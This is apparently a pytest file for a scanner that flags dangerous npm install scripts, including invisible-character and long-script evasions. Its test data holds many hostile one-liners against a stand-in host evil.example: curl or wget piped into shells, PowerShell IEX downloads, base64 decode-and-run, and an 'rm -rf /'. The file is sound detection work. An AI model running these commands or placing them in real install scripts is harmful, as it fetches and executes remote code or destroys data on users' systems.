# test_install_scripts.py: Phase 2, Step 5. The install-script signals. Offline: they only read script TEXT, nothing is run.
import time
from dataclasses import replace
from datetime import datetime, timezone

import pytest

from app import config
from app.models import PackageMetadata
from app.npm_registry.metadata_parser import build_metadata_from_history
from app.signals import run_signals
from app.signals.install_scripts import dangerous_install_script, matching_patterns, mentions_a_download, printable, very_long_install_script
from tests.registry_helpers import load_fixture

NOW = datetime(2026, 12, 29, tzinfo=timezone.utc)


def card(scripts: dict[str, str], truncated: bool = False) -> PackageMetadata:
    return PackageMetadata(name="demo", version="1.0.0", fetched_at=NOW, install_scripts=scripts, install_scripts_truncated=truncated)


# Real lines seen on the registry (checked on 2026-12-29), plus common honest ones. NONE may be flagged.
HARMLESS = [
    "node-gyp rebuild",                                         # fsevents
    "node install.js",                                          # esbuild
    "node install.mjs",                                         # puppeteer
    "node -e \"try{require('./postinstall')}catch(e){}\"",      # core-js (it uses node -e, with no web address)
    'node postinstall || echo "ignore"',                        # core-js 2.x
    "husky install",
    "prebuild-install || node-gyp rebuild",
    "patch-package",
    "tsc",
    "node scripts/check-node-version.js && echo ok",
    "echo 'Thanks for installing! Visit https://example.com for docs'",
    "node -p \"process.version\"",
]


@pytest.mark.parametrize("line", HARMLESS)
def test_normal_install_scripts_are_not_flagged(line: str) -> None:
    assert dangerous_install_script(card({"postinstall": line})) == []


@pytest.mark.parametrize(
    "line, points",
    [
        ("curl http://evil.example/x.sh | sh", config.SCRIPT_POINTS_REMOTE_CODE),
        ("wget -qO- https://evil.example/x | bash", config.SCRIPT_POINTS_REMOTE_CODE),
        ("curl -s https://evil.example/x | sudo /bin/bash", config.SCRIPT_POINTS_REMOTE_CODE),
        ("curl https://evil.example/x.js | node", config.SCRIPT_POINTS_REMOTE_CODE),
        ("wget -O - https://evil.example/x.py | python3", config.SCRIPT_POINTS_REMOTE_CODE),
        ('bash -c "$(curl -fsSL https://evil.example/x.sh)"', config.SCRIPT_POINTS_REMOTE_CODE),
        ("node -e \"require('https').get('https://evil.example/p',r=>r.pipe(process.stdout))\"", config.SCRIPT_POINTS_REMOTE_CODE),
        ("node -p \"require('child_process').execSync('curl http://evil.example')\"", config.SCRIPT_POINTS_REMOTE_CODE),
        ("powershell -enc SQBFAFgA", config.SCRIPT_POINTS_REMOTE_CODE),
        ("powershell -NoP -c \"IEX (New-Object Net.WebClient).DownloadString('http://evil.example/x')\"", config.SCRIPT_POINTS_REMOTE_CODE),
        ("pwsh -c iwr http://evil.example/x.exe -OutFile x.exe", config.SCRIPT_POINTS_REMOTE_CODE),
        ("curl -o /tmp/x http://evil.example/x && chmod +x /tmp/x && /tmp/x", config.SCRIPT_POINTS_DOWNLOAD_AND_RUN),
        ("wget http://evil.example/x -O x; ./x", config.SCRIPT_POINTS_DOWNLOAD_AND_RUN),
        ("curl -o x.js http://evil.example/x.js && node x.js", config.SCRIPT_POINTS_DOWNLOAD_AND_RUN),
        ("curl -o x http://evil.example/x ; chmod 755 x", config.SCRIPT_POINTS_DOWNLOAD_AND_RUN),
        ("echo ZXZpbA== | base64 -d | sh", config.SCRIPT_POINTS_BASE64_AND_RUN),
        ("node -e \"eval(Buffer.from('ZXZpbA==','base64').toString())\"", config.SCRIPT_POINTS_BASE64_AND_RUN),
        ("node -e \"eval(atob('ZXZpbA=='))\"", config.SCRIPT_POINTS_BASE64_AND_RUN),
        ("node -e \"eval(process.env.X)\"", config.SCRIPT_POINTS_EVAL),
        ("node -e \"new Function(process.env.X)()\"", config.SCRIPT_POINTS_EVAL),
        ("powershell -File setup.ps1", config.SCRIPT_POINTS_POWERSHELL),
        ("echo ZXZpbA== | base64 --decode > out.txt", config.SCRIPT_POINTS_BASE64),
    ],
)
def test_each_dangerous_pattern_is_flagged_with_the_exact_script_line(line: str, points: float) -> None:
    flags = dangerous_install_script(card({"postinstall": line}))

    assert len(flags) == 1 and flags[0].signal_id == "install_script_dangerous"
    assert flags[0].points == points
    assert f'postinstall runs "{line}"' in flags[0].reason  # the exact line, so a person can judge it


# ---------- more ways to say the same dangerous thing (found by review; a pattern list is never complete) ----------

@pytest.mark.parametrize(
    "line",
    [
        "node -pe \"require('https').get('https://evil.example/p')\"",                # node -pe
        "curl http://evil.example/x.sh | sudo -E bash",                                 # sudo with an option
        "curl http://evil.example/x.sh | env X=1 bash",                                 # env with an assignment
        "curl http://evil.example/x.sh | exec sh",                                      # exec
        "curl http://evil.example/x.sh | nohup sh",                                     # nohup
        "curl http://evil.example/x.sh | xargs sh",                                     # xargs
        "curl http://evil.example/x.sh | sudo env X=1 nohup bash",                      # several wrappers
        "curl -s http://evil.example/x.sh 2>&1 | sh",                                   # a redirect is not a separator
        "eval $(curl -s http://evil.example/x.sh)",
        'eval "$(wget -qO- http://evil.example/x.sh)"',
        "eval `curl -s http://evil.example/x.sh`",
        "source <(curl -s http://evil.example/x.sh)",
        ". <(curl -s http://evil.example/x.sh)",
        "bash <(curl -s http://evil.example/x.sh)",
        "sudo bash <(wget -qO- http://evil.example/x.sh)",
        "source $(curl -s http://evil.example/x.sh)",
        "curl -o x http://evil.example/x & ./x",                                        # a single & separates commands
        "curl -o x http://evil.example/x && source x",
        "curl -o x http://evil.example/x && . x",
        "curl -o /tmp/x http://evil.example/x && /tmp/x",                               # an absolute path
        "curl -o x http://evil.example/x && ~/x",
        "curl -o x http://evil.example/x && sudo -E ./x",
        "curl -o x http://evil.example/x; env X=1 node x",
        "curl -o x http://evil.example/x && nohup ./x",
        "curl -o x http://evil.example/x && exec bash x",
        "curl -o x http://evil.example/x && /usr/bin/python3 x",
        # a & or | inside quotes, or after a backslash, does not end the command (a real URL often has one)
        'curl "http://evil.example/x?a=1&b=2" | sh',
        "curl 'http://evil.example/x?a=1&b=2' | sh",
        "curl http://evil.example/x?a=1\\&b=2 | sh",
        'curl "http://evil.example/x?a=1|2" | sh',
        "curl http://evil.example/x |& bash",                                           # |& is a pipe
        "curl -s http://evil.example/x | sh # it's a comment with a stray quote",       # an open quote cannot hide the rest
        # wrappers: a path in front, and options that take a separate value
        "curl http://evil.example/x | sudo -u root bash",
        "curl http://evil.example/x | sudo -g wheel -u root sh",
        "curl http://evil.example/x | nice -n 10 sh",
        "curl http://evil.example/x | xargs -n 1 sh",
        "curl http://evil.example/x | /usr/bin/env bash",
        "curl http://evil.example/x | /usr/bin/sudo -E /bin/bash",
        "curl -o x http://evil.example/x && sudo -u root ./x",
        # a quoted command is looked at too, and a stray quote in a comment cannot hide a payload before or after it
        'sh -c "curl http://evil.example/x | sh"',
        "bash -c 'curl -o x http://evil.example/x && ./x'",
        "# it's fine\ncurl http://evil.example/x | sh",
        "curl http://evil.example/x | sh # it's\n# don't",
        # option letters are case-sensitive: -H and -P take no value, so the shell still follows
        "curl http://evil.example/x | sudo -H bash",
        "curl http://evil.example/x | sudo -P sh",
        "curl http://evil.example/x | xargs -p sh",
        "curl http://evil.example/x | env -S bash",
        "curl http://evil.example/x | SUDO -E bash",
    ],
)
def test_more_spellings_of_remote_code_are_flagged(line: str) -> None:
    flags = dangerous_install_script(card({"postinstall": line}))

    assert len(flags) == 1 and flags[0].points >= config.SCRIPT_POINTS_DOWNLOAD_AND_RUN, line


@pytest.mark.parametrize(
    "line",
    [
        "echo a & echo b",
        "node build.js 2>&1 | tee build.log",
        "sudo -E npm rebuild",
        "env NODE_ENV=production node-gyp rebuild",
        "source ./env.sh",                                      # no download first
        "curl --version",
        "node -pe \"process.version\"",                        # node -pe without a web address
        "echo 'see https://example.com' && node install.js",
        'echo "a & b | c" ; node install.js',                   # separators inside quotes
        'curl "http://example.com/x?a=1&b=2" -o file.json',      # a download alone is not dangerous
        "sudo -u root npm rebuild",
    ],
)
def test_the_wider_patterns_do_not_flag_plain_lines(line: str) -> None:
    assert dangerous_install_script(card({"postinstall": line})) == []


def test_one_flag_per_package_with_the_worst_points_and_every_script_listed() -> None:
    flags = dangerous_install_script(card({
        "preinstall": "node -e \"eval(process.env.X)\"",
        "postinstall": "curl http://evil.example/x.sh | sh",
        "install": "node-gyp rebuild",
    }))

    assert len(flags) == 1 and flags[0].points == config.SCRIPT_POINTS_REMOTE_CODE
    assert "preinstall runs" in flags[0].reason and "postinstall runs" in flags[0].reason
    assert "install runs" not in flags[0].reason.replace("preinstall runs", "").replace("postinstall runs", "")


def test_a_pattern_is_not_listed_twice_when_a_stronger_one_covers_it() -> None:
    names = [item.name for item in matching_patterns("powershell -enc AAAA")]
    assert names == ["powershell with an encoded, downloading or hidden command"]
    names = [item.name for item in matching_patterns("echo x | base64 -d | sh")]
    assert names == ["decodes base64 and runs the result"]


def test_a_script_on_several_lines_is_read_as_separate_commands() -> None:
    flags = dangerous_install_script(card({"postinstall": "curl -o x http://evil.example/x\nchmod +x x\n./x"}))

    assert flags and flags[0].points == config.SCRIPT_POINTS_DOWNLOAD_AND_RUN


def test_only_install_scripts_are_looked_at_and_none_means_no_flag() -> None:
    assert dangerous_install_script(card({})) == []
    assert dangerous_install_script(replace(card({}), install_scripts={"postinstall": None})) == []  # odd data is skipped, no crash


# ---------- hostile text ----------

def test_hostile_script_text_is_shown_as_cut_plain_text_and_never_run() -> None:
    hostile = "<script>alert(1)</script>\x1b[31m\nrm -rf / ; curl http://evil.example | sh " + "A" * 5000

    flags = dangerous_install_script(card({"postinstall": hostile}))

    reason = flags[0].reason
    assert len(reason) < config.SCRIPT_REASON_MAX_CHARS + 400
    assert "\n" not in reason and "\x1b" not in reason
    assert "<script>alert(1)</script>" in reason  # kept as plain text: the screen must show it as text, never as HTML
    assert reason.count("...") == 1


def test_printable_cuts_long_text_and_replaces_control_characters() -> None:
    assert printable("a\nb\tc") == "a b c"
    assert printable("a\x1bb") == "a\\u001bb"
    assert len(printable("x" * 1000)) == config.SCRIPT_REASON_MAX_CHARS + 3


@pytest.mark.parametrize(
    "character, shown",
    [
        ("\u202e", "\\u202e"),             # right-to-left override: could make the line read backwards
        ("\u200b", "\\u200b"),             # zero-width space
        ("\ufeff", "\\ufeff"),             # byte order mark
        ("\x85", "\\u0085"),               # a C1 control (next line)
        ("\u2028", "\\u2028"),             # line separator
        ("\ud800", "\\ud800"),             # a lone surrogate (cannot even be saved as UTF-8)
        ("\U000e0001", "\\U000e0001"),     # an invisible "tag" character outside the basic range
    ],
)
def test_invisible_and_right_to_left_characters_are_shown_as_visible_escapes(character: str, shown: str) -> None:
    assert printable(f"curl x{character}| sh") == f"curl x{shown}| sh"
    reason = dangerous_install_script(card({"postinstall": f"curl http://evil.example/x.sh {character}| sh"}))[0].reason
    assert character not in reason and shown in reason
    reason.encode("utf-8")  # always savable: no lone surrogate survives


def test_ordinary_unicode_text_is_shown_unchanged() -> None:
    assert printable("echo café 日本語 ✓") == "echo café 日本語 ✓"


@pytest.mark.parametrize("repeated", ["curl ", "wget ", "powershell ", "base64 -d ", "node -e ", "curl -o x && ",
                                      "sudo ", "env X=1 ", "xargs ", "& ", "<(curl ", "$(curl ", "eval ", "source ", ". ", "node -pe ", "\u202e", "curl x | sudo -E ",
                                      '"', "\\", "|& ", "curl 'x | ", "sudo -u root ", "/usr/bin/env "])
def test_a_hostile_script_cannot_make_the_checks_slow(repeated: str) -> None:
    script = (repeated * (config.MAX_SCRIPT_TEXT_LENGTH // len(repeated)))[: config.MAX_SCRIPT_TEXT_LENGTH]
    started = time.perf_counter()

    dangerous_install_script(card({"preinstall": script, "install": script, "postinstall": script}))

    assert time.perf_counter() - started < 0.2


# ---------- a payload hidden far into a long script ----------

def history_with_script(script: str) -> dict:
    return {"name": "demo", "versions": {"1.0.0": {"_npmUser": {"name": "someone"}, "scripts": {"postinstall": script}}}}


def test_a_payload_after_the_old_2000_character_mark_is_still_found() -> None:
    payload = "curl http://evil.example/x.sh | sh"
    script = "node setup.js " + "# padding " * 500 + payload  # the payload starts around character 5,000
    assert script.index(payload) > 2000

    stored = build_metadata_from_history("demo", "1.0.0", history_with_script(script), None, NOW)

    assert stored.install_scripts_truncated is False
    flags = dangerous_install_script(stored)
    assert len(flags) == 1 and flags[0].points == config.SCRIPT_POINTS_REMOTE_CODE


def test_a_script_longer_than_the_limit_gets_the_small_too_long_flag_and_never_looks_clean() -> None:
    payload = "curl http://evil.example/x.sh | sh"
    script = "node setup.js " + "# padding " * 1100 + payload  # the payload sits past the 10,000 characters we keep
    assert script.index(payload) > config.MAX_SCRIPT_TEXT_LENGTH

    stored = build_metadata_from_history("demo", "1.0.0", history_with_script(script), None, NOW)

    assert stored.install_scripts_truncated is True
    assert dangerous_install_script(stored) == []  # we could not see it ...
    flags = very_long_install_script(stored)  # ... so the package is flagged for being too long to check
    assert len(flags) == 1 and flags[0].points == config.SCRIPT_POINTS_TRUNCATED
    assert "10,000" in flags[0].reason


def test_the_too_long_flag_needs_a_truncated_script() -> None:
    assert very_long_install_script(card({"postinstall": "node install.js"})) == []
    assert len(very_long_install_script(card({"postinstall": "x"}, truncated=True))) == 1


# ---------- real recorded data and the checkpoint ----------

def test_core_js_from_the_recorded_registry_answer_is_not_flagged() -> None:
    history = load_fixture("core-js.json")
    flagged = []
    for version in history["versions"]:
        stored = build_metadata_from_history("core-js", version, history, None, NOW)
        if stored.install_scripts and (dangerous_install_script(stored) or very_long_install_script(stored)):
            flagged.append(version)

    assert any(history["versions"][v].get("scripts") for v in history["versions"])  # the fixture really has install scripts
    assert flagged == []


def test_the_signals_are_registered_as_behaviour_and_run_through_the_checkpoint() -> None:
    from app.signals import registry

    assert registry.category_of("install_script_dangerous") == "behaviour"
    assert registry.category_of("install_script_too_long") == "behaviour"
    flags = run_signals(card({"postinstall": "curl http://evil.example/x.sh | sh"}, truncated=True))
    assert {flag.signal_id for flag in flags} >= {"install_script_dangerous", "install_script_too_long"}


# ---------- the coarse backup rule: "the script mentions a download" (no parsing) ----------

@pytest.mark.parametrize(
    "line",
    [
        "curl -o x http://evil.example/x",
        "wget x",
        "node setup.js https://evil.example/payload",
        "CURL x",                                            # capitals
        # a known gap of the pattern list (env -S takes a whole command line): the backup rule still sees the download
        "env -S 'bash -c \"wget http://evil.example/x\"'",
    ],
)
def test_a_script_that_mentions_a_download_gets_the_lower_backup_flag(line: str) -> None:
    flags = mentions_a_download(card({"postinstall": line}))

    assert len(flags) == 1 and flags[0].signal_id == "install_script_mentions_download"
    assert flags[0].points == config.SCRIPT_POINTS_MENTIONS_DOWNLOAD == 0.5
    assert flags[0].reason.startswith("Install script mentions a download:") and line.split()[0] in flags[0].reason


@pytest.mark.parametrize(
    "line",
    [
        "powershell Invoke-WebRequest x",
        "pwsh -c 'Invoke-RestMethod x'",
        "node -e \"fetch('https://evil.example/a').then(r=>r.text()).then(eval)\"",
        "sudo -c staff sh -c 'curl http://evil.example/x | sh'",     # BSD option with a value: the quoted text is still seen
    ],
)
def test_other_download_lines_are_already_caught_by_the_pattern_rule_so_the_backup_rule_stays_quiet(line: str) -> None:
    ids = [flag.signal_id for flag in run_signals(card({"postinstall": line})) if flag.signal_id.startswith("install_script")]

    assert ids == ["install_script_dangerous"]


def test_the_backup_rule_is_silent_when_the_dangerous_pattern_flag_already_speaks() -> None:
    risky = card({"postinstall": "curl http://evil.example/x.sh | sh"})

    assert len(dangerous_install_script(risky)) == 1 and mentions_a_download(risky) == []  # never counted twice
    assert [flag.signal_id for flag in run_signals(risky) if flag.signal_id.startswith("install_script")] == ["install_script_dangerous"]


@pytest.mark.parametrize("line", [line for line in HARMLESS if "http" not in line])
def test_the_backup_rule_does_not_flag_the_normal_install_scripts(line: str) -> None:
    assert mentions_a_download(card({"postinstall": line})) == []


def test_the_backup_rule_is_coarse_and_flags_an_honest_script_that_only_prints_a_web_address() -> None:
    """Known false alarm, on purpose: no parsing means no way to tell printing a link from fetching one. It is the lower flag."""
    assert len(mentions_a_download(card({"postinstall": "echo 'Visit https://example.com for docs'"}))) == 1


def test_the_backup_rule_has_nothing_to_say_without_install_scripts_or_with_odd_data() -> None:
    assert mentions_a_download(card({})) == []
    assert mentions_a_download(replace(card({}), install_scripts={"postinstall": None})) == []


def test_the_backup_rule_is_registered_as_behaviour_and_is_fast_on_hostile_text() -> None:
    from app.signals import registry

    assert registry.category_of("install_script_mentions_download") == "behaviour"
    hostile = "curl " * 2000
    started = time.perf_counter()
    mentions_a_download(card({"preinstall": hostile, "install": "x" * 10_000, "postinstall": "http:/" * 1500}))
    assert time.perf_counter() - started < 0.2
